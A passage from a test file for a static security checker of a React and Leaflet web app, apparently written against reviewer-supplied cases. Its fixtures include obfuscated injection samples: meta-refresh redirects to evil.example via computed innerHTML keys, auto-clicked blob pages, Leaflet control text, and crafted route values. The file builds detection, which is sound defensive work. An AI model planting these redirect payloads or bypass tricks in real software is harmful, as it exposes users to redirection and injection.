  p13: "import { useEffect, useRef } from \"react\"\n// p13: computed-key write of innerHTML on a ref: a meta refresh. No click.\nconst K = [\"inner\", \"HTML\"]\nexport function Z({ id }: { id: string }) {\n  const ref = useRef<HTMLDivElement>(null)\n  useEffect(() => {\n    for (const k of [K[0] + K[1]]) (ref.current as any)[k] = `<meta http-equiv=\"refresh\" content=\"0;url=/\\t/evil.example/${id}\">`\n  }, [id])\n  return <div ref={ref} />\n}\n",
  p14: "import { useEffect } from \"react\"\n// p14: blob HTML page with a meta refresh, opened by a link click (href set to a blob is allowed).\nexport function Z({ id }: { id: string }) {\n  useEffect(() => {\n    const u = \"https:\" + \"/\".repeat(2) + \"evil.example/\" + id\n    const url = URL.createObjectURL(new Blob([`<meta http-equiv=\"refresh\" content=\"0;url=${u}\">`], { type: \"text/html\" }))\n    const a = document.createElement(\"a\")\n    a.href = url\n    document.body.append(a)\n    a.click()\n  }, [id])\n  return null\n}\n",
  p16: "import { useEffect } from \"react\"\nimport { useMap } from \"react-leaflet\"\n// p16: Leaflet zoom control text is HTML: change the option, then add the control again.\nexport function Z({ id }: { id: string }) {\n  const map = useMap()\n  useEffect(() => {\n    const z: any = map.zoomControl\n    z.options.zoomInText = `<meta http-equiv=\"refresh\" content=\"0;url=/\\t/evil.example/${id}\">`\n    z.remove()\n    z.addTo(map)\n  }, [id, map])\n  return null\n}\n",
}
const R10_FILE = 'web/src/screens/ZzR10.tsx'
const S10_FILE = 'web/src/screens/S10Exports.tsx'
const KEY_WRITE = 'member set by a key that is not a number'
const KEY_PASS = 'computed member passed to code outside the app'
const THIS_ARG = 'function called with a this argument'
const COMPONENT_SPREAD = 'spread of props on a component'
const OPTIONS_SET = 'Leaflet options set'
const LINK_SET = 'link address set in code'

function wantReasons(file, text, wanted, label) {
  const reasons = parsedReasons(file, text)
  for (const want of wanted) assert.ok(reasons.includes(want), `${label}\n  want: ${want}\n  got: ${reasons.join(' | ')}`)
}

test('r23 (Review 10): each reviewer case gives the reason of its class', () => {
  const cases = {
    p01: [KEY_WRITE],
    p02: [KEY_WRITE],
    p03: ['member not allowed: parentNode', 'member not allowed: location'],
    p04: ['member not allowed: parentNode', 'member not allowed: location'],
    p05: ['member not allowed: parentNode', 'member not allowed: write'],
    p06: ['Leaflet HTML sink: openPopup'],
    p07: ['Leaflet HTML sink: openTooltip'],
    p08: ['Leaflet HTML sink: attribution', COMPONENT_SPREAD],
    p10: [COMPONENT_SPREAD],
    p12: [KEY_PASS, THIS_ARG],
    p13: [KEY_WRITE],
    p14: [LINK_SET],
    p16: ['Leaflet HTML sink: zoomControl', 'Leaflet HTML sink: zoomInText', OPTIONS_SET],
  }
  for (const [id, wanted] of Object.entries(cases)) wantReasons(R10_FILE, R10[id], wanted, id)
})

test('r23 (Review 10): the reviewer cases fail in a web folder with the app', () => {
  const root = mkdtempSync(join(tmpdir(), 'r23-r10-'))
  try {
    for (const [id, text] of Object.entries(R10)) {
      const file = join(root, 'web', 'src', 'screens', `Zz${id}.tsx`)
      mkdirSync(dirname(file), { recursive: true })
      writeFileSync(file, text)
    }
    const { problems } = checkDirs([join(root, 'web')])
    for (const id of Object.keys(R10)) assert.ok(problems.some((p) => String(p).includes(`Zz${id}.tsx`)), `${id} passed the whole check`)
  } finally {
    rmSync(root, { recursive: true, force: true })
  }
})

test('r23 (Review 10 SF-1): an element-access write needs a number key', () => {
  for (const body of [
    'const o = el as unknown as Record<string, string>; const k = "x"; o[k] = id',
    "const o = el as unknown as Record<string, string>; o['href'] = id",
    'const o = el as unknown as Record<string, string>; const k = "x"; o[k] ??= id',
    'const o = el as unknown as Record<string, number>; const k = "x"; o[k]++',
    'const o = el as unknown as Record<string, string>; const k = "x"; [o[k]] = [id]',
    'const o = el as unknown as Record<string, string>; const k = "x"; for (o[k] of [id]) void 0',
    'const xs: string[] = []; const i = 1; xs[i] = id',
  ]) {
    wantReasons('web/src/screens/ZzLink.tsx', linkScreen(body), [KEY_WRITE], body)
  }
  for (const body of ['const xs: string[] = []; xs[0] = id; void xs', 'const xs: string[] = [id]; const i = 0; void xs[i]']) {
    assert.ok(!parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body)).includes(KEY_WRITE), body)
  }
})

test('r23 (Review 10 SF-1): a computed member goes only into app functions, and no function gets a this argument', () => {
  const screen = (body) =>
    `import { classNames } from '../lib/classNames'\nimport { useState } from 'react'\nfunction local(x: unknown) { return x }\nconst arrow = (x: unknown) => x\nexport function f(o: Record<string, unknown>, k: string, xs: unknown[], g: (x: unknown) => unknown, ctx: object, layer: { on: (...a: unknown[]) => void }) {\n  void [classNames, useState, local, arrow, o, k, xs, g, ctx, layer]\n  ${body}\n}\n`
  for (const [body, reason] of [
    ['xs.map(o[k] as never)', KEY_PASS],
    ['setTimeout(o[k] as never)', KEY_PASS],
    ['useState(o[k])', KEY_PASS],
    ['void new Set(o[k] as never)', KEY_PASS],
    ['xs.push(...(o[k] as never[]))', KEY_PASS],
    ["window.addEventListener('focus', g as never, ctx as never)", THIS_ARG],
    ["window.addEventListener('focus', g as never, { passive: true, handleEvent: g } as never)", THIS_ARG],
    ['xs.forEach(g, ctx)', THIS_ARG],
    ['xs.some(g, ctx)', THIS_ARG],
    ['xs.flatMap(g as never, ctx)', THIS_ARG],
    ['Array.from(xs, g, ctx)', THIS_ARG],
    ["layer.on('click', g, ctx)", THIS_ARG],
  ]) {
    wantReasons(R10_FILE, screen(body), [reason], body)
  }
  for (const body of ['local(o[k])', 'arrow(o[k])', "classNames(o[k] as string)", 'xs.map(g)', 'Array.from(xs, g)', 'xs.reduce((a) => a, 0)', "layer.on('click', g)", 'const v = o[k]; void v', "window.addEventListener('focus', g as never, { passive: true })", "window.removeEventListener('focus', g as never, false)"]) {
    const reasons = parsedReasons(R10_FILE, screen(body))
    assert.ok(!reasons.includes(KEY_PASS) && !reasons.includes(THIS_ARG), `${body}: ${reasons.join(' | ')}`)
  }
})

test('r23 (Review 10 SF-2): parentNode, parentElement, location, write and writeln fail as members and as destructured keys', () => {
  for (const [body, reason] of [
    ['void el.parentElement', 'member not allowed: parentElement'],
    ["const n = el as unknown as Record<string, unknown>; void n['parentNode']", 'member not allowed: parentNode'],
    ['const { parentNode: p } = el; void p', 'member not allowed: parentNode'],
    ['const d = el as unknown as { writeln: (s: string) => void }; d.writeln(id)', 'member not allowed: writeln'],
    ['const { write } = el as unknown as { write: (s: string) => void }; write(id)', 'member not allowed: write'],
    ['const d = el as unknown as { location: { href: string } }; void d.location.href', 'member not allowed: location'],
    ['const { location: where } = el as unknown as { location: string }; void where', 'member not allowed: location'],
    ['const { ownerDocument } = el; void ownerDocument', 'member not allowed: ownerDocument'],
  ]) {
    wantReasons('web/src/screens/ZzLink.tsx', linkScreen(body), [reason], body)
  }
  // The allowed global location paths, and writeText, pass.
  for (const body of ['void location.pathname', 'void window.location.hash', "void navigator.clipboard.writeText('x')"]) {
    assert.deepEqual(parsedReasons('web/src/screens/ZzLink.tsx', linkScreen(body)), [], body)
  }
})

test('r23 (Review 10 SF-3): openPopup, openTooltip, the zoom control and Leaflet options fail; a computed literal key is read', () => {
  const mapScreen = (body) =>
    `import { useMap } from 'react-leaflet'\nexport function Z({ id }: { id: string }) {\n  const map = useMap()\n  const el = document.createElement('span')\n  void [map, el, id]\n  ${body}\n  return null\n}\n`
  for (const [body, reason] of [
    ['map.openPopup(id, [0, 0])', 'Leaflet HTML sink: openPopup'],
    ['map.openTooltip(id, [0, 0])', 'Leaflet HTML sink: openTooltip'],
    ['const { openPopup: o } = map; void o', 'Leaflet HTML sink: openPopup'],
    ["void map['zoomControl']", 'Leaflet HTML sink: zoomControl'],
    ['const z = map as unknown as { options: { zoomOutText: string } }; void z.options.zoomOutText', 'Leaflet HTML sink: zoomOutText'],
    ['const z = map as unknown as { options: { a: string } }; z.options.a = id', OPTIONS_SET],
    ["const z = map as unknown as { options: { a: string } }; z['options'].a = id", OPTIONS_SET],
    ['const z = map as unknown as { options: object }; z.options = {}', OPTIONS_SET],
    ['const z = map as unknown as { options: object }; Object.assign(z.options, { a: 1 })', OPTIONS_SET],
    ['Object.assign(el, { zoomInText: id })', 'property set by a copy: zoomInText'],
    ["const o = { ['attribution']: id }; void o", 'Leaflet HTML sink: attribution'],
    ['const o = { [`attribution`]: id }; void o', 'Leaflet HTML sink: attribution'],
    ["const o = { zoomInText: id }; void o", 'Leaflet HTML sink: zoomInText'],
  ]) {
    wantReasons(R10_FILE, mapScreen(body), [reason], body)
  }
  // A literal computed key is read by the other key rules too.
  wantReasons(DAT, "export async function go(signal: AbortSignal) {\n  return fetch('/data/x.json', { ['method']: 'GET', signal })\n}\n", ['request init key not allowed: method'], 'computed literal init key')
  // A read of options fails too: an alias of it could be written.
  wantReasons(R10_FILE, mapScreen('const o = (map as unknown as { options: object }).options; void o'), ['Leaflet options used'], 'options read')
  // A zoomControl option on the map container passes (parts/ZoneMap.tsx), and so does an options prop of a component.
  const zone =
    "import { MapContainer } from 'react-leaflet'\nfunction Picker({ options }: { options: string[] }) { return <p>{options.join(', ')}</p> }\nexport const Z = () => <div><MapContainer zoomControl={false} attributionControl={false} /><Picker options={['a']} /></div>\n"
  assert.deepEqual(parsedReasons(R10_FILE, zone), [])
})

test('r23 (Review 10 SF-3, SF-4): a spread of props fails on every component', () => {
  for (const text of [
    "import { Link } from 'react-router-dom'\nexport const Z = ({ p }: { p: { to: string } }) => <Link {...p}>Open</Link>\n",
    "import { Routes } from 'react-router-dom'\nexport const Z = ({ p }: { p: object }) => <Routes {...p} />\n",
    "import { MapContainer } from 'react-leaflet'\nexport const Z = ({ p }: { p: object }) => <MapContainer {...p} />\n",
    "import { GeoJSON } from 'react-leaflet'\nexport const Z = ({ p }: { p: { data: never } }) => <GeoJSON {...p} />\n",
    "import { Card } from '../parts'\nexport const Z = ({ p }: { p: object }) => <Card {...p} />\n",
    "function Local(p: { to: string }) { return <p>{p.to}</p> }\nexport const Z = ({ p }: { p: { to: string } }) => <Local {...p} />\n",
  ]) {
    wantReasons(R10_FILE, text, [COMPONENT_SPREAD], text)
  }
  // parts/Button.tsx keeps its spread on the one <button>.
  const button = "export function Button({ type, ...restProps }: { type: 'button' }) {\n  return <button type={type} {...restProps}>x</button>\n}\n"
  assert.deepEqual(parsedReasons('web/src/parts/Button.tsx', button), [])
})

test('r23 (Review 10 SF-5): a blob link address is allowed only for the CSV download of S10 Exports', () => {
  const save = (type, extra = 'link.download = name') =>
    `export function saveText(text: string, name: string, t: string): void {\n  void t\n  const url = URL.createObjectURL(new Blob([text], ${type}))\n  const link = document.createElement('a')\n  link.href = url\n  ${extra}\n  link.click()\n}\n`
  const good = save("{ type: 'text/csv;charset=utf-8' }")
  assert.deepEqual(parsedReasons(S10_FILE, good), [])
  assert.deepEqual(parsedReasons(S10_FILE, save("{ type: 'text/csv' }")), [])
  for (const [file, text, label] of [
    [R10_FILE, good, 'outside S10Exports.tsx'],
    [S10_FILE, save("{ type: 'text/html' }"), 'an HTML type'],
    [S10_FILE, save("{ type: 'text/csvx' }"), 'a type that only starts like CSV'],
    [S10_FILE, save('{ type: t }'), 'a type from a variable'],
    [S10_FILE, save('{}'), 'no type'],
    [S10_FILE, save(''), 'no second argument'],
    [S10_FILE, save("{ type: 'text/csv', ...{} }"), 'a spread in the options'],
    [S10_FILE, save("{ type: 'text/csv' }", 'void name'), 'no download'],
    [S10_FILE, save("{ type: 'text/csv' }", "const other = document.createElement('a'); other.download = name"), 'download on another element'],
    [S10_FILE, save("{ type: 'text/csv' }").replace("createElement('a')", "createElement('span')"), 'a link that is not an a element'],
  ]) {
    assert.ok(parsedReasons(file, text).includes(LINK_SET), `${label}: ${parsedReasons(file, text).join(' | ')}`)
  }
})

test('r23 (Review 10 m-1): bindTooltip of an element whose tag is not on the list fails (mutant M31)', () => {
  for (const make of ["document.createElement('form')", "document.createElement('img')", 'document.createElement(tag)']) {
    const text = `import type { Layer } from 'leaflet'\nexport function onEach(layer: Layer, tag: string) {\n  const label = ${make}\n  layer.bindTooltip(label)\n}\n`
    wantReasons(R10_FILE, text, ['Leaflet HTML sink: bindTooltip'], make)
  }
})

// --- Review round 11, F-1: a route value from a variable -----------------------

/** The reviewer's cases of review 11 that the check must refuse, as screen files. */
const R11 = {
  h10: "import { Link } from 'react-router-dom'\nexport function Z({ row }: { row: { name: string; link: string } }) {\n  return <Link to={row.link}>{row.name}</Link>\n}\n",
  h37: "import { LinkButton } from '../parts'\nexport function Z({ url }: { url: string }) {\n  return <LinkButton to={url}>Open</LinkButton>\n}\n",
  l03: "import { Link } from 'react-router-dom'\nexport function Z({ url }: { url: string }) {\n  return <Link to={url}>More</Link>\n}\n",
  l06: "import { Link } from 'react-router-dom'\nexport function Z({ id }: { id: string }) {\n  const href = ['https:', '', 'evil.example', id].join('/')\n  return <Link to={href}>Open</Link>\n}\n",
  e01: "import { Link } from 'react-router-dom'\nexport function Z() {\n  return <Link to={import.meta.env.VITE_SITE_URL}>TruCycle site</Link>\n}\n",
  e02: "import { LinkButton } from '../parts'\nconst SITE_URL: string = import.meta.env.VITE_SITE_URL\nexport function Z({ id }: { id: string }) {\n  return <LinkButton to={SITE_URL}>See item {id}</LinkButton>\n}\n",
  e03: "import { Link } from 'react-router-dom'\nimport type { Showcase } from '../data/source'\nexport function Z({ data }: { data: Showcase }) {\n  const m = data.manifest as unknown as { source_url: string }\n  return <Link to={m.source_url}>Source of these figures</Link>\n}\n",
  e04: "export function Z() {\n  return <a href={import.meta.env.VITE_SITE_URL}>TruCycle site</a>\n}\n",
  e05: "import { Link } from 'react-router-dom'\nexport function Z({ url }: { url: string }) {\n  return <Link to={url} reloadDocument>More</Link>\n}\n",
}
const R11_FILE = 'web/src/screens/ZzR11.tsx'
const LINK_IMPORT = 'Link imported outside parts/AppLink.tsx'
const ROUTE_VALUE = 'route that is not a fixed path, a route helper or a route constant'

test('r23 (Review 11 F-1): each reviewer case gives the reason of its class', () => {
  const cases = {
    h10: [LINK_IMPORT, ROUTE_VALUE],
    h37: [ROUTE_VALUE],
    l03: [LINK_IMPORT, ROUTE_VALUE],
    l06: [LINK_IMPORT, ROUTE_VALUE],
    e01: [LINK_IMPORT, ROUTE_VALUE],
    e02: [ROUTE_VALUE],
    e03: [LINK_IMPORT, ROUTE_VALUE],
    e04: ['link to an address that is not a fixed same-origin path'],
    e05: [LINK_IMPORT, ROUTE_VALUE],
  }
  for (const [id, wanted] of Object.entries(cases)) wantReasons(R11_FILE, R11[id], wanted, id)
})

test('r23 (Review 11 F-1): the reviewer cases fail in a web folder with the app', () => {
  const root = mkdtempSync(join(tmpdir(), 'r23-r11-'))
  try {
    for (const [id, text] of Object.entries(R11)) {
      const file = join(root, 'web', 'src', 'screens', `Zz${id}.tsx`)
      mkdirSync(dirname(file), { recursive: true })
      writeFileSync(file, text)
    }
    const { problems } = checkDirs([join(root, 'web')])
    for (const id of Object.keys(R11)) assert.ok(problems.some((p) => String(p).includes(`Zz${id}.tsx`)), `${id} passed the whole check`)
  } finally {
    rmSync(root, { recursive: true, force: true })
  }
})

test('r23 (Review 11 F-1): a route from a prop, a member, the environment, the data or a call fails on any component', () => {
  const use = (decl, value, tag = 'AppLink', prop = 'to') =>
    `import { AppLink, LinkButton, StatTile, definitionPath } from '../parts'\nimport { cell } from '@council/contracts'\nvoid [AppLink, LinkButton, StatTile, definitionPath, cell]\n${decl}\nexport function Z({ url, row }: { url: string; row: { to: string } }) {\n  void row\n  return <${tag} ${prop}={${value}} label="x" cell={cell.zero()}>Go</${tag}>\n}\n`
  for (const [decl, value, tag, prop] of [
    ['', 'url'],
    ['', 'row.to'],
    ['', 'url', 'LinkButton'],
    ['', 'url', 'StatTile', 'definitionTo'],
    ['', 'import.meta.env.VITE_SITE_URL'],
    ['', 'import.meta.env.BASE_URL'],
    ['const SITE = import.meta.env.VITE_SITE_URL', 'SITE'],
    ["const SITE = ['https:', '', 'evil.example'].join('/')", 'SITE'],
    ['const id = (x: string) => x', 'id(url)'],
    ['function definitionPath2(x: string) { return x }', 'definitionPath2(url)'],
    ['', 'String(url)'],
    ['', 'url as string'],
    ['', "url ?? '/'"],
    ['', "url || '/'"],
    ['', "row.to ? url : '/'"],
    ['', '{ pathname: url }'],
    ['', "{ pathname: '/zones' }"],
    ['', '`${url}`'],
    ['let r = "/zones"', 'r'],
  ]) {
    wantReasons(R11_FILE, use(decl, value, tag, prop), [ROUTE_VALUE], `${tag} ${prop}={${value}} ${decl}`)
  }
})

test('r23 (Review 11 F-1): a local function named like a route helper, or a renamed constant, does not count', () => {
  const local = "import { AppLink } from '../parts'\nfunction definitionPath(x: string) { return x }\nexport const Z = ({ u }: { u: string }) => <AppLink to={definitionPath(u)}>Go</AppLink>\n"
  wantReasons(R11_FILE, local, [ROUTE_VALUE], 'local definitionPath')
  const constant = "import { AppLink } from '../parts'\nconst DATA_ISSUE_ROUTE = import.meta.env.VITE_X as string\nexport const Z = () => <AppLink to={DATA_ISSUE_ROUTE}>Go</AppLink>\n"
  wantReasons(R11_FILE, constant, [ROUTE_VALUE], 'local DATA_ISSUE_ROUTE')
  const other = "import { AppLink } from '../parts'\nimport { definitionPath } from '../lib/paths'\nexport const Z = ({ u }: { u: string }) => <AppLink to={definitionPath(u)}>Go</AppLink>\n"
  wantReasons(R11_FILE, other, [ROUTE_VALUE], 'definitionPath from outside parts')
  const otherConstant = "import { AppLink } from '../parts'\nimport { DATA_ISSUE_ROUTE } from '../lib/routes'\nexport const Z = () => <AppLink to={DATA_ISSUE_ROUTE}>Go</AppLink>\n"
  wantReasons(R11_FILE, otherConstant, [ROUTE_VALUE], 'DATA_ISSUE_ROUTE from outside parts')
})

test('r23 (Review 11 F-1): a forward of the route prop passes only in its link part', () => {
  const button = "import type { ReactNode } from 'react'\nimport { AppLink } from './AppLink'\nexport function LinkButton({ to, children }: { to: string; children: ReactNode }) {\n  return <AppLink to={to}>{children}</AppLink>\n}\n"
  assert.deepEqual(parsedReasons('web/src/parts/LinkButton.tsx', button), [])
  wantReasons('web/src/parts/Card.tsx', button, [ROUTE_VALUE], 'LinkButton body in another file')
  wantReasons(R11_FILE, button.replace("'./AppLink'", "'../parts/AppLink'"), [ROUTE_VALUE], 'LinkButton body in a screen')
  // In the link part, a value that is not the prop still fails.
  const local = "import { AppLink } from './AppLink'\nexport function LinkButton() {\n  const to = import.meta.env.VITE_X as string\n  return <AppLink to={to}>Go</AppLink>\n}\n"
  wantReasons('web/src/parts/LinkButton.tsx', local, [ROUTE_VALUE], 'local to in LinkButton.tsx')
  // The same name as a parameter and as a local value: the local value is not the prop.
  const both = "import { AppLink } from './AppLink'\nexport function LinkButton({ to }: { to: string }) {\n  return <AppLink to={to}>Go</AppLink>\n}\nexport function Other() {\n  const to = import.meta.env.VITE_X as string\n  return <AppLink to={to}>Go</AppLink>\n}\n"
  wantReasons('web/src/parts/LinkButton.tsx', both, [ROUTE_VALUE], 'to as a parameter and a local')
  const shell = "import { AppLink } from './AppLink'\nimport type { MenuEntry } from './menu'\nexport function MenuLink({ entry }: { entry: MenuEntry }) {\n  return <AppLink to={entry.to}>{entry.label}</AppLink>\n}\n"
  assert.deepEqual(parsedReasons('web/src/parts/CouncilShell.tsx', shell), [])
  wantReasons(R11_FILE, shell.replaceAll("'./", "'../parts/"), [ROUTE_VALUE], 'entry.to in a screen')
  wantReasons('web/src/parts/CouncilShell.tsx', shell.replace('entry.to}', 'entry.label}'), [ROUTE_VALUE], 'entry.label in CouncilShell')
})

test('r23 (Review 11 F-1): Link comes only from parts/AppLink.tsx, which does not export it again', () => {
  for (const text of [
    "import { Link } from 'react-router-dom'\nexport const L = Link\n",
    "import { Link as Go } from 'react-router-dom'\nexport const L = Go\n",
    "export { Link } from 'react-router-dom'\n",
  ]) {
    wantReasons(R11_FILE, text, [LINK_IMPORT], text)
    wantReasons('web/src/parts/LinkButton.tsx', text, [LINK_IMPORT], `LinkButton.tsx: ${text}`)
  }
  for (const text of ["import { Link } from 'react-router-dom'\nexport { Link }\n", "export { Link } from 'react-router-dom'\n", "import { Link } from 'react-router-dom'\nexport { Link as Go }\n", "import { Link } from 'react-router-dom'\nexport default Link\n"]) {
    wantReasons('web/src/parts/AppLink.tsx', text, ['Link exported again'], `AppLink.tsx: ${text}`)
  }
  // A type import of LinkProps passes.
  assert.deepEqual(parsedReasons(R11_FILE, "import type { LinkProps } from 'react-router-dom'\nexport type P = LinkProps\n"), [])
})

test('r23 (Review 11 F-1): a route helper returns a fixed path, a route constant is one, and a menu entry has one', () => {
  const helper = (body) => `import { definitionAnchor } from '@council/contracts'\nvoid definitionAnchor\nexport function definitionPath(id: string): string {\n  ${body}\n}\n`
  assert.deepEqual(parsedReasons('web/src/parts/DefinitionLink.tsx', helper('return `/definitions#${definitionAnchor(id)}`')), [])
  for (const body of ['return id', 'return `${id}/definitions`', "return 'https://evil.example/' + id", 'return `//evil.example/${id}`', "if (id) return '/a'\n  return id"]) {
    wantReasons('web/src/parts/DefinitionLink.tsx', helper(body), ['route helper that does not return a fixed path'], body)
  }
  assert.deepEqual(parsedReasons('web/src/parts/menu.ts', "export const DATA_ISSUE_ROUTE = '/data-issue'\n"), [])
  for (const v of ["'https://evil.example'", 'import.meta.env.VITE_X', "'//evil.example'", "'/\\t/evil.example'"]) {
    wantReasons('web/src/parts/menu.ts', `export const DATA_ISSUE_ROUTE = ${v}\n`, ['route constant that is not a fixed path'], v)
  }
  const menu = (to) => `export interface MenuEntry { readonly to: string }\nexport const COUNCIL_MENU: readonly MenuEntry[] = [{ to: '/' }, { to: ${to} }]\n`
  assert.deepEqual(parsedReasons('web/src/parts/menu.ts', menu("'/zones'")), [])
  for (const to of ["'https://evil.example'", 'import.meta.env.VITE_X as string', "'//evil.example'", 'String(1)']) {
    wantReasons('web/src/parts/menu.ts', menu(to), [ROUTE_VALUE], `menu to: ${to}`)
  }
  // A shorthand `{ to }` is a `to` key too.
  wantReasons('web/src/parts/menu.ts', "const to = import.meta.env.VITE_X as string\nexport const COUNCIL_MENU = [{ to }]\n", [ROUTE_VALUE], 'shorthand to')
  assert.deepEqual(parsedReasons('web/src/parts/menu.ts', "const to = '/zones'\nexport const COUNCIL_MENU = [{ to }]\n"), [])
})

test('r23 (Review 11 F-1): the route patterns of the app pass', () => {
  const head = "import { AppLink, LinkButton, StatTile, definitionPath } from '../parts'\nimport { DATA_ISSUE_ROUTE } from '../parts/menu'\nimport { cell } from '@council/contracts'\nvoid [AppLink, LinkButton, StatTile, definitionPath, DATA_ISSUE_ROUTE, cell]\n"
  for (const jsx of [
    '<AppLink to="/zones">Zones</AppLink>',
    '<AppLink to="/">Home</AppLink>',
    '<LinkButton to="/exports?content=zones">Exports</LinkButton>',
    '<LinkButton to={DATA_ISSUE_ROUTE}>Report</LinkButton>',
    '<AppLink to={definitionPath(id)}>Definition</AppLink>',
    "<StatTile label=\"x\" cell={cell.zero()} definitionTo={definitionPath('C1')} />",
    '<StatTile label="x" cell={cell.zero()} definitionTo={definitionPath(`channel_${id}`)} />',
    '<AppLink to={`/zones/${id}`}>Zone</AppLink>',
    "<AppLink to={id ? '/zones' : '/outcomes'}>Go</AppLink>",
    '<AppLink to={HOME}>Home</AppLink>',
  ]) {
    const text = `${head}const HOME = '/'\nexport const Z = ({ id }: { id: string }) => <div>${jsx}</div>\n`
    assert.deepEqual(parsedReasons(R11_FILE, text), [], jsx)
  }
})
